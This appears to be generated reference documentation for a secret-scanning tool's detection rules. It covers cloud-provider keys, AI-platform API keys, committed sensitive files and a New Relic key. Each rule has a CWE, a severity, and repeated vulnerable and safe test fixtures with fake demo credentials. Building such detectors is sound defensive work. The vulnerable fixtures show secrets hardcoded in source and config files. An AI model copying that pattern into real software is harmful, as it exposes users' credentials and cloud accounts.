**Safe example** ([`src/lib/rules/fixtures/cloud-providers.safe.env`](../src/lib/rules/fixtures/cloud-providers.safe.env)):

```dotenv
ALIBABA_CLOUD_REGION=cn-hangzhou
ALIBABA_CLOUD_ACCESS_KEY_ID=${ALIBABA_CLOUD_ACCESS_KEY_ID}
TENCENTCLOUD_REGION=ap-singapore
TENCENTCLOUD_SECRET_ID=placeholder_tencent_id
HUAWEI_REGION=cn-north-4
HUAWEICLOUD_SDK_AK=${HUAWEICLOUD_SDK_AK}
OCI_TENANCY=ocid1.tenancy.oc1..aaaaaaaapublicdemotenancyid
OCI_KEY_FILE=~/.oci/oci_api_key.pem
IBM_CLOUD_REGION=us-south
IBMCLOUD_API_KEY=your_ibm_api_key_placeholder
LINODE_REGION=us-east
LINODE_TOKEN=<LINODE_TOKEN>
VULTR_REGION=ewr
VULTR_API_KEY=placeholder_vultr_token
SCW_DEFAULT_ORGANIZATION_ID=11111111-2222-3333-4444-555555555555
SCW_ACCESS_KEY=SCWPUBLICKEYID123456
SCW_SECRET_KEY=${SCW_SECRET_KEY}
```

### SEC_CLOUD_TENCENT_SECRET

**Tencent Cloud SecretId / SecretKey**

Detects Tencent Cloud SecretId (`AKID...`) and contextual SecretKey credentials.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python, Terraform
- **Disable:** `disabledRules: ["SEC_CLOUD_TENCENT_SECRET"]` (family flag: `cloudProviderRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cloud-providers.vulnerable.env`](../src/lib/rules/fixtures/cloud-providers.vulnerable.env)):

```dotenv
ALIBABA_CLOUD_ACCESS_KEY_ID=ali_access_key_prod_9988776655
TENCENTCLOUD_SECRET_ID=tencent_secret_id_prod_9988776655
HUAWEICLOUD_SDK_AK=HUAWEICLOUDACCESSKEY998877
OCI_SIGNING_KEY=oci_rsa_signing_key_material_9988776655
IBMCLOUD_API_KEY=ibm_cloud_iam_apikey_prod_9988776655
LINODE_TOKEN=linode_pat_prod_secret_9988776655aabbccdd
VULTR_API_KEY=VULTRPRODAPIKEYVALUE9988776655AABBCC
SCW_SECRET_KEY=99887766-5544-3322-1100-aabbccddeeff
```

**Safe example** ([`src/lib/rules/fixtures/cloud-providers.safe.env`](../src/lib/rules/fixtures/cloud-providers.safe.env)):

```dotenv
ALIBABA_CLOUD_REGION=cn-hangzhou
ALIBABA_CLOUD_ACCESS_KEY_ID=${ALIBABA_CLOUD_ACCESS_KEY_ID}
TENCENTCLOUD_REGION=ap-singapore
TENCENTCLOUD_SECRET_ID=placeholder_tencent_id
HUAWEI_REGION=cn-north-4
HUAWEICLOUD_SDK_AK=${HUAWEICLOUD_SDK_AK}
OCI_TENANCY=ocid1.tenancy.oc1..aaaaaaaapublicdemotenancyid
OCI_KEY_FILE=~/.oci/oci_api_key.pem
IBM_CLOUD_REGION=us-south
IBMCLOUD_API_KEY=your_ibm_api_key_placeholder
LINODE_REGION=us-east
LINODE_TOKEN=<LINODE_TOKEN>
VULTR_REGION=ewr
VULTR_API_KEY=placeholder_vultr_token
SCW_DEFAULT_ORGANIZATION_ID=11111111-2222-3333-4444-555555555555
SCW_ACCESS_KEY=SCWPUBLICKEYID123456
SCW_SECRET_KEY=${SCW_SECRET_KEY}
```

### SEC_CLOUD_HUAWEI_SECRET

**Huawei Cloud AK/SK**

Detects Huawei Cloud AK/SK credentials using Huawei / OBS SDK and key-name context.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, Python, JavaScript, TypeScript, Terraform
- **Disable:** `disabledRules: ["SEC_CLOUD_HUAWEI_SECRET"]` (family flag: `cloudProviderRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cloud-providers.vulnerable.env`](../src/lib/rules/fixtures/cloud-providers.vulnerable.env)):

```dotenv
ALIBABA_CLOUD_ACCESS_KEY_ID=ali_access_key_prod_9988776655
TENCENTCLOUD_SECRET_ID=tencent_secret_id_prod_9988776655
HUAWEICLOUD_SDK_AK=HUAWEICLOUDACCESSKEY998877
OCI_SIGNING_KEY=oci_rsa_signing_key_material_9988776655
IBMCLOUD_API_KEY=ibm_cloud_iam_apikey_prod_9988776655
LINODE_TOKEN=linode_pat_prod_secret_9988776655aabbccdd
VULTR_API_KEY=VULTRPRODAPIKEYVALUE9988776655AABBCC
SCW_SECRET_KEY=99887766-5544-3322-1100-aabbccddeeff
```

**Safe example** ([`src/lib/rules/fixtures/cloud-providers.safe.env`](../src/lib/rules/fixtures/cloud-providers.safe.env)):

```dotenv
ALIBABA_CLOUD_REGION=cn-hangzhou
ALIBABA_CLOUD_ACCESS_KEY_ID=${ALIBABA_CLOUD_ACCESS_KEY_ID}
TENCENTCLOUD_REGION=ap-singapore
TENCENTCLOUD_SECRET_ID=placeholder_tencent_id
HUAWEI_REGION=cn-north-4
HUAWEICLOUD_SDK_AK=${HUAWEICLOUD_SDK_AK}
OCI_TENANCY=ocid1.tenancy.oc1..aaaaaaaapublicdemotenancyid
OCI_KEY_FILE=~/.oci/oci_api_key.pem
IBM_CLOUD_REGION=us-south
IBMCLOUD_API_KEY=your_ibm_api_key_placeholder
LINODE_REGION=us-east
LINODE_TOKEN=<LINODE_TOKEN>
VULTR_REGION=ewr
VULTR_API_KEY=placeholder_vultr_token
SCW_DEFAULT_ORGANIZATION_ID=11111111-2222-3333-4444-555555555555
SCW_ACCESS_KEY=SCWPUBLICKEYID123456
SCW_SECRET_KEY=${SCW_SECRET_KEY}
```

### SEC_CLOUD_ORACLE_SIGNING_KEY

**Oracle Cloud (OCI) API Signing Key**

Detects Oracle Cloud inline API signing private keys and passphrases while ignoring public OCIDs.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, OCI Config, Python, Terraform
- **Disable:** `disabledRules: ["SEC_CLOUD_ORACLE_SIGNING_KEY"]` (family flag: `cloudProviderRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cloud-providers.vulnerable.env`](../src/lib/rules/fixtures/cloud-providers.vulnerable.env)):

```dotenv
ALIBABA_CLOUD_ACCESS_KEY_ID=ali_access_key_prod_9988776655
TENCENTCLOUD_SECRET_ID=tencent_secret_id_prod_9988776655
HUAWEICLOUD_SDK_AK=HUAWEICLOUDACCESSKEY998877
OCI_SIGNING_KEY=oci_rsa_signing_key_material_9988776655
IBMCLOUD_API_KEY=ibm_cloud_iam_apikey_prod_9988776655
LINODE_TOKEN=linode_pat_prod_secret_9988776655aabbccdd
VULTR_API_KEY=VULTRPRODAPIKEYVALUE9988776655AABBCC
SCW_SECRET_KEY=99887766-5544-3322-1100-aabbccddeeff
```

**Safe example** ([`src/lib/rules/fixtures/cloud-providers.safe.env`](../src/lib/rules/fixtures/cloud-providers.safe.env)):

```dotenv
ALIBABA_CLOUD_REGION=cn-hangzhou
ALIBABA_CLOUD_ACCESS_KEY_ID=${ALIBABA_CLOUD_ACCESS_KEY_ID}
TENCENTCLOUD_REGION=ap-singapore
TENCENTCLOUD_SECRET_ID=placeholder_tencent_id
HUAWEI_REGION=cn-north-4
HUAWEICLOUD_SDK_AK=${HUAWEICLOUD_SDK_AK}
OCI_TENANCY=ocid1.tenancy.oc1..aaaaaaaapublicdemotenancyid
OCI_KEY_FILE=~/.oci/oci_api_key.pem
IBM_CLOUD_REGION=us-south
IBMCLOUD_API_KEY=your_ibm_api_key_placeholder
LINODE_REGION=us-east
LINODE_TOKEN=<LINODE_TOKEN>
VULTR_REGION=ewr
VULTR_API_KEY=placeholder_vultr_token
SCW_DEFAULT_ORGANIZATION_ID=11111111-2222-3333-4444-555555555555
SCW_ACCESS_KEY=SCWPUBLICKEYID123456
SCW_SECRET_KEY=${SCW_SECRET_KEY}
```

### SEC_CLOUD_IBM_CLOUD_KEY

**IBM Cloud API Key**

Detects IBM Cloud IAM API keys via explicit key names and IBM Cloud SDK context.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python, Terraform
- **Disable:** `disabledRules: ["SEC_CLOUD_IBM_CLOUD_KEY"]` (family flag: `cloudProviderRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cloud-providers.vulnerable.env`](../src/lib/rules/fixtures/cloud-providers.vulnerable.env)):

```dotenv
ALIBABA_CLOUD_ACCESS_KEY_ID=ali_access_key_prod_9988776655
TENCENTCLOUD_SECRET_ID=tencent_secret_id_prod_9988776655
HUAWEICLOUD_SDK_AK=HUAWEICLOUDACCESSKEY998877
OCI_SIGNING_KEY=oci_rsa_signing_key_material_9988776655
IBMCLOUD_API_KEY=ibm_cloud_iam_apikey_prod_9988776655
LINODE_TOKEN=linode_pat_prod_secret_9988776655aabbccdd
VULTR_API_KEY=VULTRPRODAPIKEYVALUE9988776655AABBCC
SCW_SECRET_KEY=99887766-5544-3322-1100-aabbccddeeff
```

**Safe example** ([`src/lib/rules/fixtures/cloud-providers.safe.env`](../src/lib/rules/fixtures/cloud-providers.safe.env)):

```dotenv
ALIBABA_CLOUD_REGION=cn-hangzhou
ALIBABA_CLOUD_ACCESS_KEY_ID=${ALIBABA_CLOUD_ACCESS_KEY_ID}
TENCENTCLOUD_REGION=ap-singapore
TENCENTCLOUD_SECRET_ID=placeholder_tencent_id
HUAWEI_REGION=cn-north-4
HUAWEICLOUD_SDK_AK=${HUAWEICLOUD_SDK_AK}
OCI_TENANCY=ocid1.tenancy.oc1..aaaaaaaapublicdemotenancyid
OCI_KEY_FILE=~/.oci/oci_api_key.pem
IBM_CLOUD_REGION=us-south
IBMCLOUD_API_KEY=your_ibm_api_key_placeholder
LINODE_REGION=us-east
LINODE_TOKEN=<LINODE_TOKEN>
VULTR_REGION=ewr
VULTR_API_KEY=placeholder_vultr_token
SCW_DEFAULT_ORGANIZATION_ID=11111111-2222-3333-4444-555555555555
SCW_ACCESS_KEY=SCWPUBLICKEYID123456
SCW_SECRET_KEY=${SCW_SECRET_KEY}
```

### SEC_CLOUD_LINODE_TOKEN

**Linode Personal Access Token**

Detects Linode APIv4 personal access tokens with Linode key-name or endpoint context.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, Shell, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_CLOUD_LINODE_TOKEN"]` (family flag: `cloudProviderRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cloud-providers.vulnerable.env`](../src/lib/rules/fixtures/cloud-providers.vulnerable.env)):

```dotenv
ALIBABA_CLOUD_ACCESS_KEY_ID=ali_access_key_prod_9988776655
TENCENTCLOUD_SECRET_ID=tencent_secret_id_prod_9988776655
HUAWEICLOUD_SDK_AK=HUAWEICLOUDACCESSKEY998877
OCI_SIGNING_KEY=oci_rsa_signing_key_material_9988776655
IBMCLOUD_API_KEY=ibm_cloud_iam_apikey_prod_9988776655
LINODE_TOKEN=linode_pat_prod_secret_9988776655aabbccdd
VULTR_API_KEY=VULTRPRODAPIKEYVALUE9988776655AABBCC
SCW_SECRET_KEY=99887766-5544-3322-1100-aabbccddeeff
```

**Safe example** ([`src/lib/rules/fixtures/cloud-providers.safe.env`](../src/lib/rules/fixtures/cloud-providers.safe.env)):

```dotenv
ALIBABA_CLOUD_REGION=cn-hangzhou
ALIBABA_CLOUD_ACCESS_KEY_ID=${ALIBABA_CLOUD_ACCESS_KEY_ID}
TENCENTCLOUD_REGION=ap-singapore
TENCENTCLOUD_SECRET_ID=placeholder_tencent_id
HUAWEI_REGION=cn-north-4
HUAWEICLOUD_SDK_AK=${HUAWEICLOUD_SDK_AK}
OCI_TENANCY=ocid1.tenancy.oc1..aaaaaaaapublicdemotenancyid
OCI_KEY_FILE=~/.oci/oci_api_key.pem
IBM_CLOUD_REGION=us-south
IBMCLOUD_API_KEY=your_ibm_api_key_placeholder
LINODE_REGION=us-east
LINODE_TOKEN=<LINODE_TOKEN>
VULTR_REGION=ewr
VULTR_API_KEY=placeholder_vultr_token
SCW_DEFAULT_ORGANIZATION_ID=11111111-2222-3333-4444-555555555555
SCW_ACCESS_KEY=SCWPUBLICKEYID123456
SCW_SECRET_KEY=${SCW_SECRET_KEY}
```

### SEC_CLOUD_VULTR_TOKEN

**Vultr API Token**

Detects Vultr API keys with Vultr key-name or API endpoint context.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, Shell, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_CLOUD_VULTR_TOKEN"]` (family flag: `cloudProviderRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cloud-providers.vulnerable.env`](../src/lib/rules/fixtures/cloud-providers.vulnerable.env)):

```dotenv
ALIBABA_CLOUD_ACCESS_KEY_ID=ali_access_key_prod_9988776655
TENCENTCLOUD_SECRET_ID=tencent_secret_id_prod_9988776655
HUAWEICLOUD_SDK_AK=HUAWEICLOUDACCESSKEY998877
OCI_SIGNING_KEY=oci_rsa_signing_key_material_9988776655
IBMCLOUD_API_KEY=ibm_cloud_iam_apikey_prod_9988776655
LINODE_TOKEN=linode_pat_prod_secret_9988776655aabbccdd
VULTR_API_KEY=VULTRPRODAPIKEYVALUE9988776655AABBCC
SCW_SECRET_KEY=99887766-5544-3322-1100-aabbccddeeff
```

**Safe example** ([`src/lib/rules/fixtures/cloud-providers.safe.env`](../src/lib/rules/fixtures/cloud-providers.safe.env)):

```dotenv
ALIBABA_CLOUD_REGION=cn-hangzhou
ALIBABA_CLOUD_ACCESS_KEY_ID=${ALIBABA_CLOUD_ACCESS_KEY_ID}
TENCENTCLOUD_REGION=ap-singapore
TENCENTCLOUD_SECRET_ID=placeholder_tencent_id
HUAWEI_REGION=cn-north-4
HUAWEICLOUD_SDK_AK=${HUAWEICLOUD_SDK_AK}
OCI_TENANCY=ocid1.tenancy.oc1..aaaaaaaapublicdemotenancyid
OCI_KEY_FILE=~/.oci/oci_api_key.pem
IBM_CLOUD_REGION=us-south
IBMCLOUD_API_KEY=your_ibm_api_key_placeholder
LINODE_REGION=us-east
LINODE_TOKEN=<LINODE_TOKEN>
VULTR_REGION=ewr
VULTR_API_KEY=placeholder_vultr_token
SCW_DEFAULT_ORGANIZATION_ID=11111111-2222-3333-4444-555555555555
SCW_ACCESS_KEY=SCWPUBLICKEYID123456
SCW_SECRET_KEY=${SCW_SECRET_KEY}
```

### SEC_CLOUD_SCALEWAY_TOKEN

**Scaleway Secret Key**

Detects Scaleway secret keys (`SCW_SECRET_KEY`, `X-Auth-Token`) while ignoring non-secret UUIDs.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python, Terraform
- **Disable:** `disabledRules: ["SEC_CLOUD_SCALEWAY_TOKEN"]` (family flag: `cloudProviderRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cloud-providers.vulnerable.env`](../src/lib/rules/fixtures/cloud-providers.vulnerable.env)):

```dotenv
ALIBABA_CLOUD_ACCESS_KEY_ID=ali_access_key_prod_9988776655
TENCENTCLOUD_SECRET_ID=tencent_secret_id_prod_9988776655
HUAWEICLOUD_SDK_AK=HUAWEICLOUDACCESSKEY998877
OCI_SIGNING_KEY=oci_rsa_signing_key_material_9988776655
IBMCLOUD_API_KEY=ibm_cloud_iam_apikey_prod_9988776655
LINODE_TOKEN=linode_pat_prod_secret_9988776655aabbccdd
VULTR_API_KEY=VULTRPRODAPIKEYVALUE9988776655AABBCC
SCW_SECRET_KEY=99887766-5544-3322-1100-aabbccddeeff
```

**Safe example** ([`src/lib/rules/fixtures/cloud-providers.safe.env`](../src/lib/rules/fixtures/cloud-providers.safe.env)):

```dotenv
ALIBABA_CLOUD_REGION=cn-hangzhou
ALIBABA_CLOUD_ACCESS_KEY_ID=${ALIBABA_CLOUD_ACCESS_KEY_ID}
TENCENTCLOUD_REGION=ap-singapore
TENCENTCLOUD_SECRET_ID=placeholder_tencent_id
HUAWEI_REGION=cn-north-4
HUAWEICLOUD_SDK_AK=${HUAWEICLOUD_SDK_AK}
OCI_TENANCY=ocid1.tenancy.oc1..aaaaaaaapublicdemotenancyid
OCI_KEY_FILE=~/.oci/oci_api_key.pem
IBM_CLOUD_REGION=us-south
IBMCLOUD_API_KEY=your_ibm_api_key_placeholder
LINODE_REGION=us-east
LINODE_TOKEN=<LINODE_TOKEN>
VULTR_REGION=ewr
VULTR_API_KEY=placeholder_vultr_token
SCW_DEFAULT_ORGANIZATION_ID=11111111-2222-3333-4444-555555555555
SCW_ACCESS_KEY=SCWPUBLICKEYID123456
SCW_SECRET_KEY=${SCW_SECRET_KEY}
```

### SEC_SENSITIVE_FILE_NAME

**Committed Sensitive File Name or Key Material**

Flags newly added private key files (.pem, .key, id_rsa), .env files, keystores, and database dumps committed outside example variants.

- **CWE:** `CWE-200`
- **Severity:** `HIGH`
- **Languages:** All Repositories
- **Disable:** `disabledRules: ["SEC_SENSITIVE_FILE_NAME"]`

**Vulnerable example** ([`src/lib/rules/sensitive-file-rules.test.ts`](../src/lib/rules/sensitive-file-rules.test.ts)):

```text
+++ b/.env.production
```

**Safe example** ([`src/lib/rules/sensitive-file-rules.test.ts`](../src/lib/rules/sensitive-file-rules.test.ts)):

```text
+++ b/.env.example
```

### SEC_AI_HUGGINGFACE_TOKEN

**Hugging Face User Access Token Exposed**

Detects hardcoded Hugging Face tokens (`hf_*`, `HF_TOKEN`, `HUGGINGFACEHUB_API_TOKEN`) with spend risk remediation.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Python, Jupyter Notebooks (.ipynb), TypeScript, JavaScript, Configs
- **Disable:** `disabledRules: ["SEC_AI_HUGGINGFACE_TOKEN"]` (family flag: `aiPlatformKeyRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/ai-platform-keys.vulnerable.py`](../src/lib/rules/fixtures/ai-platform-keys.vulnerable.py)):

```python
# Positive fixture: AI platform keys committed in a Python script (#2993)

HUGGINGFACEHUB_API_TOKEN = "hf_demo_env_value_for_static_fixture_99887766"
COHERE_API_KEY = "cohere_demo_key_value_998877665544332211"
REPLICATE_API_TOKEN = "r8_demo_replicate_key_998877665544332211"
MISTRAL_API_KEY = "mistral_demo_api_key_998877665544332211"
PERPLEXITY_API_KEY = "pplx_demo_api_key_998877665544332211"
ELEVENLABS_API_KEY = "eleven_demo_api_key_998877665544332211"
```

**Safe example** ([`src/lib/rules/fixtures/ai-platform-keys.safe.py`](../src/lib/rules/fixtures/ai-platform-keys.safe.py)):

```python
# Negative fixture: environment variable lookups and placeholders only (#2993)
import os

HUGGINGFACEHUB_API_TOKEN = os.environ["HUGGINGFACEHUB_API_TOKEN"]
COHERE_API_KEY = os.getenv("COHERE_API_KEY")
REPLICATE_API_TOKEN = os.environ.get("REPLICATE_API_TOKEN", "")
MISTRAL_API_KEY = "YOUR_MISTRAL_API_KEY"
PERPLEXITY_API_KEY = "${PERPLEXITY_API_KEY}"
ELEVENLABS_API_KEY = "placeholder_elevenlabs_key"

# Env var names documented without literal values:
SUPPORTED_ENV_VARS = [
    "HF_TOKEN",
    "COHERE_API_KEY",
    "REPLICATE_API_TOKEN",
    "MISTRAL_API_KEY",
    "PERPLEXITY_API_KEY",
    "ELEVENLABS_API_KEY",
]
```

### SEC_AI_COHERE_KEY

**Cohere API Key Exposed**

Detects hardcoded Cohere API keys (`COHERE_API_KEY`, `CO_API_KEY`, `cohere.Client`) with spend risk remediation.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Python, Jupyter Notebooks (.ipynb), TypeScript, JavaScript, Configs
- **Disable:** `disabledRules: ["SEC_AI_COHERE_KEY"]` (family flag: `aiPlatformKeyRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/ai-platform-keys.vulnerable.py`](../src/lib/rules/fixtures/ai-platform-keys.vulnerable.py)):

```python
# Positive fixture: AI platform keys committed in a Python script (#2993)

HUGGINGFACEHUB_API_TOKEN = "hf_demo_env_value_for_static_fixture_99887766"
COHERE_API_KEY = "cohere_demo_key_value_998877665544332211"
REPLICATE_API_TOKEN = "r8_demo_replicate_key_998877665544332211"
MISTRAL_API_KEY = "mistral_demo_api_key_998877665544332211"
PERPLEXITY_API_KEY = "pplx_demo_api_key_998877665544332211"
ELEVENLABS_API_KEY = "eleven_demo_api_key_998877665544332211"
```

**Safe example** ([`src/lib/rules/fixtures/ai-platform-keys.safe.py`](../src/lib/rules/fixtures/ai-platform-keys.safe.py)):

```python
# Negative fixture: environment variable lookups and placeholders only (#2993)
import os

HUGGINGFACEHUB_API_TOKEN = os.environ["HUGGINGFACEHUB_API_TOKEN"]
COHERE_API_KEY = os.getenv("COHERE_API_KEY")
REPLICATE_API_TOKEN = os.environ.get("REPLICATE_API_TOKEN", "")
MISTRAL_API_KEY = "YOUR_MISTRAL_API_KEY"
PERPLEXITY_API_KEY = "${PERPLEXITY_API_KEY}"
ELEVENLABS_API_KEY = "placeholder_elevenlabs_key"

# Env var names documented without literal values:
SUPPORTED_ENV_VARS = [
    "HF_TOKEN",
    "COHERE_API_KEY",
    "REPLICATE_API_TOKEN",
    "MISTRAL_API_KEY",
    "PERPLEXITY_API_KEY",
    "ELEVENLABS_API_KEY",
]
```

### SEC_AI_REPLICATE_TOKEN

**Replicate API Token Exposed**

Detects hardcoded Replicate API tokens (`r8_*`, `REPLICATE_API_TOKEN`) with GPU spend risk remediation.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Python, Jupyter Notebooks (.ipynb), TypeScript, JavaScript, Configs
- **Disable:** `disabledRules: ["SEC_AI_REPLICATE_TOKEN"]` (family flag: `aiPlatformKeyRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/ai-platform-keys.vulnerable.py`](../src/lib/rules/fixtures/ai-platform-keys.vulnerable.py)):

```python
# Positive fixture: AI platform keys committed in a Python script (#2993)

HUGGINGFACEHUB_API_TOKEN = "hf_demo_env_value_for_static_fixture_99887766"
COHERE_API_KEY = "cohere_demo_key_value_998877665544332211"
REPLICATE_API_TOKEN = "r8_demo_replicate_key_998877665544332211"
MISTRAL_API_KEY = "mistral_demo_api_key_998877665544332211"
PERPLEXITY_API_KEY = "pplx_demo_api_key_998877665544332211"
ELEVENLABS_API_KEY = "eleven_demo_api_key_998877665544332211"
```

**Safe example** ([`src/lib/rules/fixtures/ai-platform-keys.safe.py`](../src/lib/rules/fixtures/ai-platform-keys.safe.py)):

```python
# Negative fixture: environment variable lookups and placeholders only (#2993)
import os

HUGGINGFACEHUB_API_TOKEN = os.environ["HUGGINGFACEHUB_API_TOKEN"]
COHERE_API_KEY = os.getenv("COHERE_API_KEY")
REPLICATE_API_TOKEN = os.environ.get("REPLICATE_API_TOKEN", "")
MISTRAL_API_KEY = "YOUR_MISTRAL_API_KEY"
PERPLEXITY_API_KEY = "${PERPLEXITY_API_KEY}"
ELEVENLABS_API_KEY = "placeholder_elevenlabs_key"

# Env var names documented without literal values:
SUPPORTED_ENV_VARS = [
    "HF_TOKEN",
    "COHERE_API_KEY",
    "REPLICATE_API_TOKEN",
    "MISTRAL_API_KEY",
    "PERPLEXITY_API_KEY",
    "ELEVENLABS_API_KEY",
]
```

### SEC_AI_MISTRAL_KEY

**Mistral API Key Exposed**

Detects hardcoded Mistral AI API keys (`MISTRAL_API_KEY`, `Mistral(api_key=...)`) with spend risk remediation.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Python, Jupyter Notebooks (.ipynb), TypeScript, JavaScript, Configs
- **Disable:** `disabledRules: ["SEC_AI_MISTRAL_KEY"]` (family flag: `aiPlatformKeyRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/ai-platform-keys.vulnerable.py`](../src/lib/rules/fixtures/ai-platform-keys.vulnerable.py)):

```python
# Positive fixture: AI platform keys committed in a Python script (#2993)

HUGGINGFACEHUB_API_TOKEN = "hf_demo_env_value_for_static_fixture_99887766"
COHERE_API_KEY = "cohere_demo_key_value_998877665544332211"
REPLICATE_API_TOKEN = "r8_demo_replicate_key_998877665544332211"
MISTRAL_API_KEY = "mistral_demo_api_key_998877665544332211"
PERPLEXITY_API_KEY = "pplx_demo_api_key_998877665544332211"
ELEVENLABS_API_KEY = "eleven_demo_api_key_998877665544332211"
```

**Safe example** ([`src/lib/rules/fixtures/ai-platform-keys.safe.py`](../src/lib/rules/fixtures/ai-platform-keys.safe.py)):

```python
# Negative fixture: environment variable lookups and placeholders only (#2993)
import os

HUGGINGFACEHUB_API_TOKEN = os.environ["HUGGINGFACEHUB_API_TOKEN"]
COHERE_API_KEY = os.getenv("COHERE_API_KEY")
REPLICATE_API_TOKEN = os.environ.get("REPLICATE_API_TOKEN", "")
MISTRAL_API_KEY = "YOUR_MISTRAL_API_KEY"
PERPLEXITY_API_KEY = "${PERPLEXITY_API_KEY}"
ELEVENLABS_API_KEY = "placeholder_elevenlabs_key"

# Env var names documented without literal values:
SUPPORTED_ENV_VARS = [
    "HF_TOKEN",
    "COHERE_API_KEY",
    "REPLICATE_API_TOKEN",
    "MISTRAL_API_KEY",
    "PERPLEXITY_API_KEY",
    "ELEVENLABS_API_KEY",
]
```

### SEC_AI_PERPLEXITY_KEY

**Perplexity API Key Exposed**

Detects hardcoded Perplexity API keys (`pplx-*`, `PERPLEXITY_API_KEY`) with spend risk remediation.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Python, Jupyter Notebooks (.ipynb), TypeScript, JavaScript, Configs
- **Disable:** `disabledRules: ["SEC_AI_PERPLEXITY_KEY"]` (family flag: `aiPlatformKeyRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/ai-platform-keys.vulnerable.py`](../src/lib/rules/fixtures/ai-platform-keys.vulnerable.py)):

```python
# Positive fixture: AI platform keys committed in a Python script (#2993)

HUGGINGFACEHUB_API_TOKEN = "hf_demo_env_value_for_static_fixture_99887766"
COHERE_API_KEY = "cohere_demo_key_value_998877665544332211"
REPLICATE_API_TOKEN = "r8_demo_replicate_key_998877665544332211"
MISTRAL_API_KEY = "mistral_demo_api_key_998877665544332211"
PERPLEXITY_API_KEY = "pplx_demo_api_key_998877665544332211"
ELEVENLABS_API_KEY = "eleven_demo_api_key_998877665544332211"
```

**Safe example** ([`src/lib/rules/fixtures/ai-platform-keys.safe.py`](../src/lib/rules/fixtures/ai-platform-keys.safe.py)):

```python
# Negative fixture: environment variable lookups and placeholders only (#2993)
import os

HUGGINGFACEHUB_API_TOKEN = os.environ["HUGGINGFACEHUB_API_TOKEN"]
COHERE_API_KEY = os.getenv("COHERE_API_KEY")
REPLICATE_API_TOKEN = os.environ.get("REPLICATE_API_TOKEN", "")
MISTRAL_API_KEY = "YOUR_MISTRAL_API_KEY"
PERPLEXITY_API_KEY = "${PERPLEXITY_API_KEY}"
ELEVENLABS_API_KEY = "placeholder_elevenlabs_key"

# Env var names documented without literal values:
SUPPORTED_ENV_VARS = [
    "HF_TOKEN",
    "COHERE_API_KEY",
    "REPLICATE_API_TOKEN",
    "MISTRAL_API_KEY",
    "PERPLEXITY_API_KEY",
    "ELEVENLABS_API_KEY",
]
```

### SEC_AI_ELEVENLABS_KEY

**ElevenLabs API Key Exposed**

Detects hardcoded ElevenLabs API keys (`ELEVENLABS_API_KEY`, `xi-api-key`, `ElevenLabs`, contextual `sk_*`) with spend risk remediation.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Python, Jupyter Notebooks (.ipynb), TypeScript, JavaScript, Configs
- **Disable:** `disabledRules: ["SEC_AI_ELEVENLABS_KEY"]` (family flag: `aiPlatformKeyRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/ai-platform-keys.vulnerable.py`](../src/lib/rules/fixtures/ai-platform-keys.vulnerable.py)):

```python
# Positive fixture: AI platform keys committed in a Python script (#2993)

HUGGINGFACEHUB_API_TOKEN = "hf_demo_env_value_for_static_fixture_99887766"
COHERE_API_KEY = "cohere_demo_key_value_998877665544332211"
REPLICATE_API_TOKEN = "r8_demo_replicate_key_998877665544332211"
MISTRAL_API_KEY = "mistral_demo_api_key_998877665544332211"
PERPLEXITY_API_KEY = "pplx_demo_api_key_998877665544332211"
ELEVENLABS_API_KEY = "eleven_demo_api_key_998877665544332211"
```

**Safe example** ([`src/lib/rules/fixtures/ai-platform-keys.safe.py`](../src/lib/rules/fixtures/ai-platform-keys.safe.py)):

```python
# Negative fixture: environment variable lookups and placeholders only (#2993)
import os

HUGGINGFACEHUB_API_TOKEN = os.environ["HUGGINGFACEHUB_API_TOKEN"]
COHERE_API_KEY = os.getenv("COHERE_API_KEY")
REPLICATE_API_TOKEN = os.environ.get("REPLICATE_API_TOKEN", "")
MISTRAL_API_KEY = "YOUR_MISTRAL_API_KEY"
PERPLEXITY_API_KEY = "${PERPLEXITY_API_KEY}"
ELEVENLABS_API_KEY = "placeholder_elevenlabs_key"

# Env var names documented without literal values:
SUPPORTED_ENV_VARS = [
    "HF_TOKEN",
    "COHERE_API_KEY",
    "REPLICATE_API_TOKEN",
    "MISTRAL_API_KEY",
    "PERPLEXITY_API_KEY",
    "ELEVENLABS_API_KEY",
]
```

### SEC_MONITORING_NEW_RELIC_USER_KEY

**New Relic User API Key Exposed**

Detects privileged New Relic user keys (`NRAK-*`) while ignoring public `NRJS-*` browser license keys.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source & Config Files
- **Disable:** `disabledRules: ["SEC_MONITORING_NEW_RELIC_USER_KEY"]` (family flag: `monitoringKeyRulesEnabled: false`)

